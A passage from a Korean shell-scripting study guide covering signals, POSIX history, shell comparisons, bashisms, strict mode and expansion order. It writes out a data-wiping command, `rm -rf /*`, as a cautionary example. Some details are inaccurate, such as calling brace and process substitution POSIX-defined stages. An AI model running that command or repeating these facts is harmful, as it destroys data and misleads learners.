> "Each signal has a current disposition, which determines how the process behaves when it is delivered the signal... A process can change the disposition of a signal using sigaction(2) or signal(2). Using these system calls, a process can elect one of the following behaviors to occur on delivery of the signal: perform the default action; ignore the signal; or catch the signal with a signal handler... SIGKILL and SIGSTOP cannot be caught, blocked, or ignored."

**번역(요약):** 모든 시그널은 현재 처리 방식(disposition)을 가지며, 이는 시그널이 전달(deliver)될 때 프로세스가 어떻게 동작할지를 결정한다. 프로세스는 `sigaction(2)` 또는 `signal(2)`로 시그널의 처리 방식을 바꿀 수 있는데, (1) 기본 동작(default action) 수행, (2) 시그널 무시(ignore), (3) 시그널 핸들러로 잡기(catch) 세 가지 중 하나를 선택할 수 있다. 단, `SIGKILL`(9번)과 `SIGSTOP`(19번)은 잡거나 차단하거나 무시할 수 없다.

**해설 요점:**

- 쉘 `trap` 명령은 본질적으로 `sigaction(2)`의 사용자 레벨 래퍼이다.
- 스크립트 임시 파일 정리는 보통 `trap 'rm -f $TMP' EXIT HUP INT TERM` 패턴으로 작성한다. `EXIT`는 정상 종료, `HUP`는 터미널 끊김(Hangup), `INT`는 키보드 인터럽트(Ctrl+C), `TERM`은 `kill` 기본 시그널이다.
- `kill -9`는 `SIGKILL`이며 프로세스가 `trap`을 걸어둘 수 없으므로 정리 코드가 실행되지 않는다. 따라서 운영 스크립트에는 `kill` 대신 `kill -TERM` (혹은 `pkill`)을 먼저 보내고 여유를 둔 뒤에 `-9`를 사용하는 것이 안전하다.

**본문 연결:** §5.7 "디버깅 기법"(`trap` 예시), §9.4 다이어그램 3(파이프라인 데이터 흐름·SIGPIPE), §9.5 시그널 박스.

#### 9.1.4 standards(7) — Linux man-pages 6.16 (UNIX 표준 계보)

**원문 발췌(`man 7 standards`):**

> "V7: Version 7 (also known as Seventh Edition) UNIX, released by AT&T/Bell Labs in 1979. After this point, UNIX systems diverged into two main dialects: BSD and System V... POSIX.2: IEEE Std 1003.2-1992, describing commands and utilities... POSIX.1-2017: This revision of POSIX is technically identical to POSIX.1-2008 with Technical Corrigenda 1 and 2 applied."

**번역(요약):** V7은 1979년 AT&T/벨 연구소가 발표한 Version 7 UNIX이며, 이후 UNIX는 BSD와 System V 두 큰 갈래로 분화한다. POSIX.2(IEEE Std 1003.2-1992)는 명령과 유틸리티(commands and utilities)를 기술하는 표준이며, 2001년 POSIX.1-2001로 POSIX.1과 통합되었다. 가장 최신 판본인 POSIX.1-2017은 POSIX.1-2008에 기술 정정본(Technical Corrigenda) 1·2를 적용한 것과 기술적으로 동일하며, 2018년 판 SUSv4와도 일치한다.

**해설 요점:**

- 쉘 스크립트의 "원조"는 1979년 V7에 포함된 `sh`이며, 개발자는 Stephen Bourne. V7 이전의 Thompson shell(`sh`, Ken Thompson 작성)은 스크립트 제어 구조가 빈약했다.
- POSIX.2(1992)에서 쉘 언어가 표준화되었고, 이후 POSIX.1에 통합되었다.
- 1995년 UNIX 95, 1998년 UNIX 98, 2003년 UNIX 03 브랜드가 각각 SUSv1, SUSv2, SUSv3 준수 시스템에 부여된다.

**본문 연결:** §2 "배경과 필요성", §4 "분류·종류·비교"(Bourne Shell·Korn Shell 등의 연대기적 위치).

#### 9.1.5 GeeksforGeeks "Introduction to Operating System" (2026-04-14 개정)

**원문 발췌:**

> "Shell is the outermost layer of the Operating System and handles user interaction. It interprets input for the OS and handles the output from the OS... It provides an interface for user interaction, typically through: Command-Line Interface (CLI), (e.g., Bash, PowerShell); Graphical User Interface (GUI), (e.g., Windows desktop, macOS Finder)."

**번역(요약):** 셸은 운영체제의 가장 바깥 층(outermost layer)으로 사용자 상호작용을 담당하며, 사용자가 입력한 명령을 해석해 OS로 전달하고 OS의 출력을 사용자에게 보여 준다. OS의 사용자 인터페이스는 일반적으로 CLI(예: Bash, PowerShell)와 GUI(예: Windows 데스크톱, macOS Finder) 두 가지로 제공된다.

**해설 요점:**

- 본문 §1에서 "쉘은 명령어 해석기"라고 정의한 것과 정확히 같은 의미이다.
- 쉘 스크립트는 CLI 명령을 파일로 묶은 형태이므로, GUI 중심 환경에서도 자동화·배포·시스템 관리에 여전히 필수적이다.
- 리눅스 배포판은 기본 로그인 셸로 bash·dash(우분투 `sh` 심볼릭 링크)·zsh 등을 채택하며, macOS는 10.15 Catalina부터 zsh를 기본 셸로 지정했다.

**본문 연결:** §1 "개념 정의", §4 "분류·종류·비교".

### 9.2 POSIX Shell 표준 단원 — 계보·준수·확장 차이

정처산기와 실무에서 "POSIX sh로 작성하라"거나 "bashism을 피하라"는 요구가 왜 반복되는지를 이해하려면, 쉘이라는 범주 안에 수많은 구현체가 있고 각각이 표준 준수 수준과 확장 기능에서 차이가 크다는 사실을 먼저 받아들여야 한다. 같은 "쉘 스크립트"라는 이름으로 불리더라도, `#!/bin/sh`로 시작하는 파일과 `#!/bin/bash`로 시작하는 파일의 허용 문법이 다르고, 같은 bash라도 3.x와 5.x에서 기본 옵션과 지원 기능이 다르다. 본 절은 이러한 다층 구조를 정리한다.

#### 9.2.1 POSIX sh(Bourne shell) 진화

쉘의 뿌리는 1971년 Ken Thompson이 작성한 **Thompson shell**(`sh`)이다. 이 셸은 단순 파이프라인과 리다이렉션, 기본 제어 흐름은 제공했지만, 변수·함수·제어 구조가 불완전해 복잡한 스크립트 작성에는 부적합했다. 1977년~1979년 AT&T 벨 연구소의 Stephen Bourne이 차세대 셸로 **Bourne shell**(역시 `sh`)을 개발했고, 이것이 1979년 **Version 7 UNIX(V7)** 에 탑재되면서 사실상 UNIX 기본 셸로 자리 잡았다. Bourne shell은 오늘날 우리가 아는 `if/then/else/fi`, `for ... do ... done`, `case ... esac`, `while ... do ... done`, 함수 선언, 위치 매개변수(`$1`, `$2`, ...), 환경 변수 등 **쉘 스크립트의 핵심 구문 구조**를 확립했다.

1980년대 중반 System V Release 4(SVR4, 1989)가 등장하면서 **ksh(Korn shell)** 의 기능 — 산술 확장, 명령 이력(history), 내장된 `getopts` — 이 주류로 편입됐다. 1992년 IEEE는 XCU 위원회를 통해 셸 언어를 표준화한 **IEEE Std 1003.2-1992(POSIX.2)** 를 발행했고, 여기서 "POSIX sh"의 기초가 정의되었다. 이후 POSIX.1과 POSIX.2가 2001년 **POSIX.1-2001(SUSv3)** 로 통합되면서 쉘 관련 규격은 POSIX.1의 XCU 볼륨으로 자리를 옮겼다. 현재 유효한 최신판은 **IEEE Std 1003.1-2017** 이며, 2018년 판 SUSv4와 내용이 동일하다.

정리하면 쉘의 표준 계보는 다음과 같이 읽을 수 있다.

```
Thompson sh (1971, V6) → Bourne sh (1977, V7) → ksh (1983, AT&T)
          ↓                                          ↓
   System V / BSD 분화                          기능 흡수
          ↓                                          ↓
   POSIX.2 (1992) → POSIX.1-2001 (SUSv3) → POSIX.1-2008 (SUSv4) → POSIX.1-2017 (SUSv4 2018 edition)
          ↓
   bash (1989, GNU), dash (1997, Almquist → Debian 포크), zsh (1990), mksh(MirBSD Korn)
```

각 판본의 "쉘" 관련 변경은 대체로 확장 기능 추가(array 관련 옵션, process substitution 등)와 기존 기능의 명시적 삭제(`$[...]` 산술 표기의 의무성 폐지 등)로 요약된다. 시험에서는 "POSIX.2에서 쉘 언어가 표준화되었고, 2001년 POSIX.1에 통합되었다"는 사실 정도만 알면 충분하다.

#### 9.2.2 Shell 종류 계보 — sh/bash/zsh/csh/tcsh/ksh/dash/fish

| 셸 | 발표 연도 | 개발자/조직 | 계보 | 주요 특징 | 2026년 주 사용처 |
| --- | --- | --- | --- | --- | --- |
| `sh` (Bourne) | 1979 | S. Bourne, AT&T | Thompson sh의 후계, V7 기본 | `if/for/while/case`, 위치 매개변수 등 기반 문법 확립 | 역사적 의미(현재는 `dash`/`bash --posix` 등이 대체) |
| `csh` | 1978 | Bill Joy, UCB | BSD 독자 | C 언어 유사 문법, `alias`, history | BSD 유산, 현대 실무 거의 사용 안 함 |
| `tcsh` | 1983 | Ken Greer | csh 확장 | command-line completion, line editing | FreeBSD/NetBSD 기본 root 셸 |
| `ksh` (Korn) | 1983 | David Korn, AT&T | Bourne sh 상위호환 | 배열, `getopts`, vi/emacs 편집 모드, arithmetic | AIX/Solaris 기본, Perl 등장 전까지 스크립트 주력 |
| `bash` | 1989 | Brian Fox, GNU | Bourne sh + csh/ksh 기능 흡수 | 연관 배열(4.0+), `[[ ]]`, `$(( ))`, `<(...)` process substitution | Linux 기본, macOS 10.14 이하 기본 |
| `zsh` | 1990 | Paul Falstad | ksh 기반 + 독자 확장 | 고급 탭 완성, 테마(oh-my-zsh), 확장 글로빙(`**/*.c`) | macOS 10.15+ 기본, 개발자 커스터마이즈용 |
| `ash`/`dash` | 1989/1997 | Kenneth Almquist | 미니멀 POSIX sh | 경량, 빠른 기동, POSIX 준수 엄격 | Debian/Ubuntu `/bin/sh`, Alpine Linux 기본 |
| `fish` | 2005 | Axel Liljencrantz | 독자 설계 | POSIX 비호환, 자동 제안, 사용자 친화 | 개발자 대화형 셸로 일부 사용 |
| `mksh` | 2003 | Thorsten Glaser | MirBSD ksh 포크 | pdksh 계열, Android 기본 시스템 셸 | Android `/system/bin/sh` |

**시험 포인트:**

- Bourne shell 계열(sh, bash, ksh, zsh, dash, mksh)과 csh 계열(csh, tcsh), 그리고 비호환 셸(fish)을 구분할 수 있어야 한다.
- Linux 배포판의 `/bin/sh`가 실제로 무엇인지는 배포판별로 다르다. Debian/Ubuntu는 `dash`, RHEL/CentOS/Fedora는 `bash --posix`, Alpine은 `busybox ash`.
- macOS는 10.15 Catalina(2019)부터 기본 로그인 셸이 `bash` 3.2에서 `zsh`로 바뀌었다. `bash` 4.x 이상을 쓰려면 Homebrew로 별도 설치가 필요하다. 이는 GPLv3 라이선스 문제로 Apple이 구형 3.2만 번들하기 때문이다.

#### 9.2.3 Shell 기능 비교 — 표준 vs 확장

다음은 정처산기 수준에서 자주 혼동되는 기능들의 POSIX sh vs bash 비교표이다.

| 기능 | POSIX sh | bash | zsh | ksh93 | dash | 비고 |
| --- | --- | --- | --- | --- | --- | --- |
| `[ ... ]` (POSIX 테스트) | 필수 | 지원 | 지원 | 지원 | 지원 | 모든 셸에서 이식 가능 |
| `[[ ... ]]` (확장 테스트) | **없음** | 지원 | 지원 | 지원 | **없음** | bashism (dash 스크립트에서 쓰면 "not found" 오류) |
| `$(( ... ))` 산술 확장 | 필수(POSIX.1-2001 이후) | 지원 | 지원 | 지원 | 지원 | 이식 가능 |
| `(( ... ))` 산술 평가 명령 | 없음 | 지원 | 지원 | 지원 | 없음 | bashism |
| `$( ... )` 명령 치환 | 필수 | 지원 | 지원 | 지원 | 지원 | 이식 가능 (권장) |
| `` ` ... ` `` 백틱 명령 치환 | 필수 | 지원 | 지원 | 지원 | 지원 | 레거시, 중첩 난해(비권장) |
| 인덱스 배열 `arr[0]` | **없음** | 지원 | 지원 | 지원 | **없음** | bashism |
| 연관 배열 `declare -A` | **없음** | 4.0+ | 지원 | 지원 | **없음** | 매우 버전 의존적 |
| Process substitution `<(cmd)` | **없음** | 지원 | 지원 | 지원 | **없음** | bashism |
| Here-document `<<EOF` | 필수 | 지원 | 지원 | 지원 | 지원 | 이식 가능 |
| Here-string `<<<` | **없음** | 지원 | 지원 | 지원 | **없음** | bashism |
| Brace expansion `{a,b,c}` | **없음** | 지원 | 지원 | 지원 | **없음** | bashism |
| Tilde expansion `~user` | 필수 | 지원 | 지원 | 지원 | 지원 | 이식 가능 |
| `local` 키워드 | 없음(비표준) | 지원 | 지원 | `typeset` 사용 | 지원(Debian 확장) | POSIX 밖, 그러나 대부분 지원 |
| `function name { ... }` 선언 | 없음(비표준) | 지원 | 지원 | 지원 | 지원 | POSIX는 `name() { ... }`만 규정 |
| `$RANDOM` | 없음 | 지원 | 지원 | 지원 | 없음 | bashism, 보안용 난수로는 부적합 |
| `$PIPESTATUS` | 없음 | 지원 | 지원 | 지원 | 없음 | 파이프라인 중간 종료 코드 배열 |
| `printf` 내장 | 필수 | 지원 | 지원 | 지원 | 지원 | `echo`보다 이식성 우수 |
| `read -r` | 필수 | 지원 | 지원 | 지원 | 지원 | 이식 가능 |
| `readarray`/`mapfile` | 없음 | 4.0+ | 없음 | 없음 | 없음 | bash 전용 |

**실무 원칙:**

1. 이식성이 중요한 시스템 스크립트(예: `/etc/init.d/` 초기화 스크립트, POSIX sh 가정)는 `#!/bin/sh` shebang을 사용하고 위 표에서 "없음"인 기능을 피한다.
2. 개발 편의와 가독성이 중요한 개인·팀 스크립트는 `#!/bin/bash` shebang을 쓰고 `[[ ]]`, 배열, `$(())` 등 확장을 활용한다.
3. 두 경우가 혼재하면 스크립트 헤더에 `set -euo pipefail`을 명시하고, `shellcheck`로 정적 분석을 돌린다.

#### 9.2.4 POSIX compliance vs bashism — 대표 사례

다음은 "POSIX에서는 돌지 않지만 bash에서는 돈다"는 대표적 함정 사례이다.

```bash
#!/bin/sh
# 아래 코드는 dash/ash 등 POSIX sh에서 실패한다
arr=(apple banana cherry)        # 배열 선언 실패 (POSIX sh 미지원)
if [[ "$foo" == bar* ]]; then    # [[ ]] 자체 문법 오류
  echo "matched"
fi
read -p "prompt> " ans           # -p 옵션은 bash 확장 (POSIX는 미정의)
echo $'hello\nworld'             # $'...' ANSI-C 인용은 bashism
cat <<<"$foo"                    # here-string <<< 미지원
```

이러한 코드를 실제로 Ubuntu의 `/bin/sh` (즉 `dash`)로 실행하면 "Syntax error" 또는 "not found" 메시지를 토해 낸다. 이식 가능한 대안은 아래와 같다.

```bash
#!/bin/sh
# POSIX 호환 버전
set -- apple banana cherry              # 배열 대신 위치 매개변수 활용
for fruit in "$@"; do echo "$fruit"; done

case "$foo" in
  bar*) echo "matched" ;;
esac                                    # [[ ]] 대신 case 패턴

printf "prompt> "; read ans             # read -p 대신 printf + read 분리

printf 'hello\nworld\n'                 # $'...' 대신 printf

echo "$foo" | some_command              # here-string 대신 echo | pipe
```

#### 9.2.5 Shell redirection — 파일 디스크립터와 exec

쉘은 유닉스의 "모든 것은 파일이다(everything is a file)" 철학을 충실히 따른다. 표준 입력(fd 0), 표준 출력(fd 1), 표준 오류(fd 2) 외에도 쉘은 `exec` 내장 명령을 통해 임의의 파일 디스크립터를 열고 닫을 수 있다.

```bash
# fd 3 을 로그 파일에 할당
exec 3> /tmp/mylog.txt
echo "세션 시작: $(date)" >&3      # fd 3 으로 출력
echo "진행 중..." >&3
exec 3>&-                          # fd 3 닫기

# 입력/출력을 동시에 리다이렉트
exec < input.txt > output.txt 2> error.txt
# 이후 스크립트 전체가 위 파일들을 사용

# fd 복제
exec 4>&1                          # fd 4가 원래 stdout을 가리키게
exec 1> >(tee -a all.log)          # stdout을 tee로 돌리기
# ... 작업 ...
exec 1>&4                          # stdout 복원
exec 4>&-
```

이 중 `exec 2>&1` 같은 형태는 본문 §5.5에서 설명한 표현과 동일하며, 확장하면 복잡한 로깅 파이프라인도 구성할 수 있다.

#### 9.2.6 Shell options — strict mode 상세

`set` 명령으로 설정하는 옵션은 스크립트 전체의 거동에 큰 영향을 준다. 정처산기에서는 `-e`, `-x`, `-u`, `-o pipefail`의 네 가지가 가장 자주 출제된다.

| 옵션 | 긴 이름 | 동작 | 주의 |
| --- | --- | --- | --- |
| `-e` | `errexit` | 어떤 명령이라도 0이 아닌 종료 코드를 내면 즉시 스크립트 종료 | `if/while/until` 조건, `!` 부정, `cmd \|\| fallback` 패턴은 예외 |
| `-u` | `nounset` | 정의되지 않은 변수 참조 시 오류 | `${var:-default}` 형태로 기본값 부여 가능 |
| `-x` | `xtrace` | 실행되는 명령·확장 결과를 stderr에 출력 | `PS4` 변수로 prefix 커스터마이즈 |
| `-o pipefail` | (장형만) | 파이프라인 중 한 명령이라도 실패하면 전체를 실패로 취급 | POSIX 외 확장(bash/zsh/ksh 지원) |
| `-n` | `noexec` | 문법 검사만 수행하고 실행하지 않음 | CI에서 스크립트 검증에 활용 |
| `-v` | `verbose` | 읽어 들인 줄을 그대로 stderr에 출력 | `-x`와 함께 쓰면 더 상세 |
| `-C` | `noclobber` | `>` 리다이렉트가 기존 파일을 덮어쓰지 못하게 | `>|` 로 강제 덮어쓰기 가능 |
| `-f` | `noglob` | 경로명 확장(glob) 비활성화 | `*`, `?`, `[...]` 그대로 전달 |

실무에서는 스크립트 상단에 다음 한 줄을 두는 것이 사실상 관행이다.

```bash
#!/usr/bin/env bash
set -Eeuo pipefail
IFS=$'\n\t'
```

- `-E`(`errtrace`)는 `-e`를 서브쉘·함수까지 상속시키고, `ERR` 트랩이 제대로 동작하게 한다.
- `IFS=$'\n\t'`는 단어 분리 기본값을 공백·탭·개행 대신 개행·탭만으로 바꿔, 공백이 포함된 파일명에도 안전한 루프를 돌리게 한다(Aaron Maxwell의 "Unofficial Bash Strict Mode"로 널리 알려진 패턴).

#### 9.2.7 Shell expansions — POSIX에 규정된 8단계 확장

POSIX.1-2017 XCU Section 2.6은 쉘이 단어(word)를 실행 전 인자로 변환할 때 수행하는 **확장(expansion)** 의 순서를 정의한다. 이 순서를 외워 두면 디버깅 시 "왜 따옴표 안인데 변수 치환이 되지?" 같은 당혹감이 줄어든다.

1. **Brace expansion(중괄호 확장)** — `{a,b,c}` → `a b c`. bashism이라 POSIX sh에는 없지만, bash는 이 단계를 가장 먼저 수행한다.
2. **Tilde expansion(틸드 확장)** — `~` → `$HOME`, `~user` → user의 홈 디렉터리.
3. **Parameter expansion(매개변수 확장)** — `$var`, `${var}`, `${var:-default}`, `${var##prefix}`, `${var%%suffix}`, `${var/pattern/replacement}` 등.
4. **Command substitution(명령 치환)** — `$(cmd)` 혹은 `` `cmd` ``.
5. **Arithmetic expansion(산술 확장)** — `$(( ... ))`.
6. **Process substitution(프로세스 치환)** — `<(cmd)`, `>(cmd)`. bashism.
7. **Word splitting(단어 분리)** — `IFS` 기반으로 결과 문자열을 인자로 분리. 따옴표 없는 변수 치환에서만 일어난다.
8. **Pathname expansion(경로명 확장/glob)** — `*`, `?`, `[...]` 패턴이 매칭되는 파일명 목록으로 교체.

이 외에 **quote removal(인용 제거)** 이 마지막 단계로 수행되어 각 단어의 따옴표와 이스케이프가 제거된다. 시험에서는 "1→8 순서"와 함께 "큰따옴표 `"..."` 안에서는 단어 분리와 경로명 확장이 일어나지 않는다"는 점이 자주 물린다.

#### 9.2.8 ShellCheck와 ShellSpec — 품질 도구

2012년에 공개된 **ShellCheck**(Vidar Holen 작성)는 사실상 업계 표준 정적 분석기다. `shellcheck script.sh`를 실행하면 bashism 탐지, 누락된 따옴표, 오타 같은 일반적 버그를 SC0001 ~ SC9999 번호로 지적한다. 주요 대응 방침은 다음과 같다.

- `SC2086`: 따옴표 없는 변수 — `"$var"` 로 감싼다.
- `SC2155`: `local var=$(cmd)` 형태가 종료 코드를 숨긴다 — 선언과 대입을 분리한다.
- `SC2034`: 사용되지 않은 변수 — 변수명 앞에 `_`를 붙여 의도를 표시한다.

**ShellSpec**(2018, KineticKim 작성)은 BDD 스타일의 쉘 테스트 프레임워크다. `.spec.sh` 파일에 `Describe / It / The / should equal` 구문으로 검증을 기술하면, 여러 셸(`bash`, `dash`, `ksh`, `zsh`, `busybox`) 상에서 교차 실행이 가능하다. 유사 도구로 **bats-core**(bash 전용), **sharness**(git 공식 테스트 하네스) 등이 있다.

### 9.3 Shell 비교 표 — 기본 OS·기능 요약

| 항목 | `sh` (Bourne) | `bash` | `zsh` | `csh` | `tcsh` | `ksh` (AT&T) | `dash` | `fish` |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| POSIX 준수 | 원형(POSIX.2의 기준) | `--posix` 모드 | `emulate sh` 옵션 | 비호환 | 비호환 | POSIX + 확장 | 엄격 준수 | 비호환 (의도적) |
| 인덱스 배열 | 없음 | 지원 | 지원 | 지원 (csh arr) | 지원 | 지원 | 없음 | 지원 |
| 연관 배열 | 없음 | 4.0+ | 지원 | 없음 | 없음 | ksh93+ | 없음 | 없음 (다른 구조로 처리) |
| 산술 확장 `$(())` | 없음(후기 Bourne만) | 지원 | 지원 | `@ x = 1+2` 형식 | `@ x = 1+2` 형식 | 지원 | 지원 | `math "1+2"` |
| 명령 치환 `$(...)` | 백틱만 | 지원 | 지원 | 백틱 (중첩 취약) | 백틱 | 지원 | 지원 | `(cmd)` |
| Process substitution `<()` | 없음 | 지원 | 지원 | 없음 | 없음 | ksh93+ | 없음 | `cmd \| psub` |
| Tab completion | 없음 | programmable | 매우 강력 | 기초 | 우수 | 기초 | 없음 | 자동 제안 포함 |
| 기본 탑재 OS | 역사적(UNIX V7) | Linux 대부분 · macOS ≤10.14 | macOS ≥10.15 · Kali | 구형 BSD | FreeBSD root · NetBSD | AIX · Solaris | Debian/Ubuntu `/bin/sh` · Alpine | 선택 설치 |
| 스크립트 shebang | `#!/bin/sh` | `#!/bin/bash`, `#!/usr/bin/env bash` | `#!/bin/zsh` | `#!/bin/csh -f` | `#!/bin/tcsh -f` | `#!/bin/ksh` | `#!/bin/sh`(Debian) | `#!/usr/bin/env fish` |
| 설정 파일 | `.profile` | `.bashrc`, `.bash_profile` | `.zshrc`, `.zprofile` | `.cshrc` | `.tcshrc` | `.kshrc` | `.profile` | `~/.config/fish/config.fish` |

※ 맨 윗줄 "POSIX 준수"에서 "원형"은 해당 셸이 POSIX sh 표준의 모범(예: Bourne shell)임을 뜻하며, 정확한 현재 표준 준수 구현은 dash나 bash --posix에 가깝다.

### 9.4 신규 Mermaid 다이어그램 5종

#### 9.4.1 Shell 진화 계보 (`flowchart TD`)

```mermaid
flowchart TD
    subgraph AT["AT&T 계열"]
        TH["Thompson sh<br/>(1971, V6)"]
        BO["Bourne sh<br/>(1977, V7)"]
        KSH["Korn shell<br/>(1983, SVR4)"]
        DASH["Almquist sh<br/>(1989)"]
    end
    subgraph BSD["BSD 계열"]
        CSH["C shell<br/>(1978, 2BSD)"]
        TCSH["tcsh<br/>(1983)"]
    end
    subgraph GNU["GNU/오픈소스"]
        BASH["bash<br/>(1989, GNU)"]
        ZSH["zsh<br/>(1990, 독자 확장)"]
        FISH["fish<br/>(2005, 독자 설계)"]
    end
    subgraph POSIX_G["표준화"]
        P2["POSIX.2 (1992)"]
        P1["POSIX.1-2001 (SUSv3)"]
        P17["POSIX.1-2017 (SUSv4 2018)"]
    end
    TH --> BO
    BO --> KSH
    BO --> BASH
    BO --> DASH
    TH --> CSH
    CSH --> TCSH
    KSH --> ZSH
    BO --> P2
    KSH --> P2
    P2 --> P1
    P1 --> P17
    P17 -.영향.-> BASH
    P17 -.영향.-> ZSH
    P17 -.엄격 준수.-> DASH
    DASH -->|Debian 포크| DEB["Debian dash<br/>(1997)"]
    ZSH --> MACOS["macOS ≥10.15 기본"]
    BASH --> LINUX["Linux 대부분 기본"]
```

#### 9.4.2 Shell 명령어 파싱 단계 (`flowchart LR`)

```mermaid
flowchart LR
    A[입력 라인] --> B["Tokenize<br/>(토큰 분리)"]
    B --> C["Alias 확장<br/>(대화형)"]
    C --> D["구문 해석<br/>(AST 생성)"]
    D --> E["Expansion<br/>(8단계)"]
    E --> F["Redirection<br/>(fd 재배치)"]
    F --> G["Command<br/>lookup"]
    G --> H{유형?}
    H -->|Builtin| I["내장 명령 실행"]
    H -->|Function| J["함수 호출"]
    H -->|External| K["fork() + exec()"]
    I --> L[종료 코드 $?]
    J --> L
    K --> L
    L --> M[다음 명령]
    style E fill:#fffbe6,stroke:#d4b106
    style F fill:#e6f7ff,stroke:#1890ff
    style K fill:#fff2e8,stroke:#fa541c
```

#### 9.4.3 파이프라인 데이터 흐름과 SIGPIPE (`sequenceDiagram`)

```mermaid
sequenceDiagram
    participant P as Producer<br/>(cat bigfile)
    participant K as Kernel<br/>Pipe Buffer (64KB)
    participant C as Consumer<br/>(head -n 10)
    P->>K: write() — 청크 1
    K-->>C: read() — 청크 1
    P->>K: write() — 청크 2
    K-->>C: read() — 처음 10줄
    C->>C: 10줄 받음 → 종료
    C-->>K: close(read end)
    P->>K: write() — 청크 3
    K-->>P: SIGPIPE
    Note over P: 기본 동작: 프로세스 종료
    Note over P,K: trap SIGPIPE 했다면<br/>EPIPE 오류만 반환
    Note right of K: PIPE_BUF ≤ 4096 원자적
```

#### 9.4.4 Shell expansions 순서 (`flowchart TD`)

```mermaid
flowchart TD
    IN["입력 단어<br/>echo {A,B}~/{$X,$Y}/$(date +%s)/*.log"]
    IN --> E1["1. Brace expansion<br/>{A,B} → A, B"]
    E1 --> E2["2. Tilde expansion<br/>~ → /home/user"]
    E2 --> E3["3. Parameter expansion<br/>$X, $Y 치환"]
    E3 --> E4["4. Command substitution<br/>$(date +%s) 실행"]
    E4 --> E5["5. Arithmetic expansion<br/>$(( ... )) 계산"]
    E5 --> E6["6. Process substitution<br/><(cmd), >(cmd)"]
    E6 --> E7["7. Word splitting<br/>IFS 기반 분리"]
    E7 --> E8["8. Pathname expansion<br/>*.log 매칭"]
    E8 --> QR["Quote removal<br/>따옴표 제거"]
    QR --> EXEC["실행 가능한 인자 배열"]
    style E3 fill:#e6f7ff,stroke:#1890ff
    style E4 fill:#fffbe6,stroke:#d4b106
    style E7 fill:#fff2e8,stroke:#fa541c
    style E8 fill:#f9f0ff,stroke:#722ed1
```

#### 9.4.5 프로세스 제어 상태 (`stateDiagram-v2`)

```mermaid
stateDiagram-v2
    [*] --> FG: command &<br/>없이 실행
    [*] --> BG: command &<br/>후위 실행
    FG --> SUSP: Ctrl+Z<br/>(SIGTSTP)
    SUSP --> BG: bg %1
    SUSP --> FG: fg %1
    BG --> FG: fg %1
    FG --> TERM: Ctrl+C<br/>(SIGINT)
    FG --> KILL: kill -9<br/>(SIGKILL)
    BG --> KILL
    BG --> TERM: kill %1
    FG --> DONE: 정상 종료<br/>(exit 0)
    BG --> DONE
    TERM --> [*]
    KILL --> [*]
    DONE --> [*]
    note right of SUSP
        jobs 명령으로 조회 가능
        "[1]+ Stopped"
    end note
    note left of KILL
        SIGKILL·SIGSTOP은
        trap 불가
    end note
```

### 9.5 심화 박스

#### 9.5.1 Box — bash vs POSIX sh 차이 (bashism 완전 정리)

"bashism"은 bash에서는 동작하지만 POSIX sh 표준에는 규정되지 않은 문법·기능을 통칭하는 은어다. 많은 시스템 스크립트가 `#!/bin/sh` shebang을 쓰지만 실제로는 bash 전용 기능에 의존해, Debian 같은 배포판이 `/bin/sh`를 `dash`로 전환하자 대거 깨진 사례가 2000년대 중반에 빈번했다. 이를 기점으로 `checkbashisms`(devscripts 패키지)·`shellcheck` 같은 도구가 발달했다.

대표적인 bashism을 범주별로 정리하면 다음과 같다.

1. **테스트 구문**: `[[ ... ]]`, `[[ str1 =~ regex ]]`, `[[ a < b ]]`. POSIX는 `[ ... ]`만 보장하며, 정규식 비교는 외부 `expr`이나 `grep`을 사용해야 한다.
2. **배열**: `arr=(a b c)`, `${arr[@]}`, `${!arr[@]}`, `declare -A`. POSIX sh는 단일 값 변수만 지원한다.
3. **확장 표기**: `{1..10}` range brace, `{01..10}` zero-padded, `<(cmd)` process substitution, `<<<"hello"` here-string, `$'\n'` ANSI-C quote.
4. **산술**: `(( x++ ))` 평가 명령, `let x=5`. POSIX는 `$(( ... ))` 확장과 `expr`만 규정.
5. **파라미터 확장 고급**: `${var,,}`(소문자화), `${var^^}`(대문자화), `${var/pattern/repl}` 패턴 치환. POSIX는 `${var##...}`, `${var%%...}`까지만 규정.
6. **리다이렉션**: `&>`(stdout+stderr), `|&`(bash 4.0+ short for `2>&1 |`). POSIX는 `> file 2>&1` 형태만.
7. **read 옵션**: `read -p prompt`, `read -n N`, `read -t TIMEOUT`, `read -a arr`. POSIX `read`는 기본 동작만.
8. **printf 확장**: `%q`(쉘 이스케이프 형식), `-v var` (결과를 변수에 저장). POSIX `printf`는 기본 포맷만.
9. **내장 명령**: `source`(POSIX는 `.` 만), `declare`, `typeset` 없음, `mapfile`/`readarray` 없음, `coproc` 없음.
10. **프로세스 관리**: `wait -n`(여러 자식 중 아무거나), `jobs -l`, `disown` 등 — POSIX는 `wait [pid]`와 `jobs`만 기본 규정.

**시험 포인트:** 정처산기 수준에서는 `[[ ]]` 와 `[ ]`의 차이, 배열 지원 여부, `$((...))` vs `expr`의 이식성 차이 정도만 구분하면 충분하다. 그 이상은 실무 역량이다.

#### 9.5.2 Box — Shell strict mode의 각 플래그 의미

`set -Eeuo pipefail` 한 줄을 해독해 보자.

- **`-E`(errtrace)**: `-e`가 `ERR` 트랩을 함수·서브쉘까지 상속시키도록 한다. 기본 `-e`만으로는 `foo() { cmd; }` 내부에서 `cmd` 실패가 상위 트랩을 건너뛸 수 있다.
- **`-e`(errexit)**: 단일 명령이 0이 아닌 종료 코드를 반환하면 스크립트 즉시 종료. 단, `if/while/until` 조건부, `&&`/`||`로 연결된 좌측, `!`로 부정된 명령은 `-e` 대상이 아니다. 이 예외 때문에 `set -e`만 믿으면 일부 오류가 조용히 지나갈 수 있다.
- **`-u`(nounset)**: 정의되지 않은 변수를 참조하면 오류. "`$VAR` 오타 때문에 빈 문자열로 치환되어 `rm -rf /$VAR/*`가 `rm -rf /*`로 변해 시스템이 날아간" 전설적 참사를 막아 준다. 기본값이 필요하면 `${VAR:-default}` 형태를 써야 한다.
- **`-o pipefail`**: `cmd1 | cmd2 | cmd3`에서 기본 동작은 마지막 명령(`cmd3`)의 종료 코드만 파이프라인 전체의 상태로 본다. `pipefail`을 켜면 `cmd1`이 실패해도 파이프라인이 실패로 판정된다. `false | true`의 종료 코드가 `0`(기본)에서 `1`(`pipefail`)로 바뀌는 것이 전형적 예시이다.

추가로 `IFS=$'\n\t'`를 설정하면 공백 포함 파일명에 대한 `for f in $(find ...); do ...` 루프가 깨지는 전통적 버그를 막을 수 있다. 이 네 줄 묶음이 Aaron Maxwell의 "Unofficial Bash Strict Mode"라는 이름으로 2014년 이래 표준 패턴으로 굳었다.

```bash
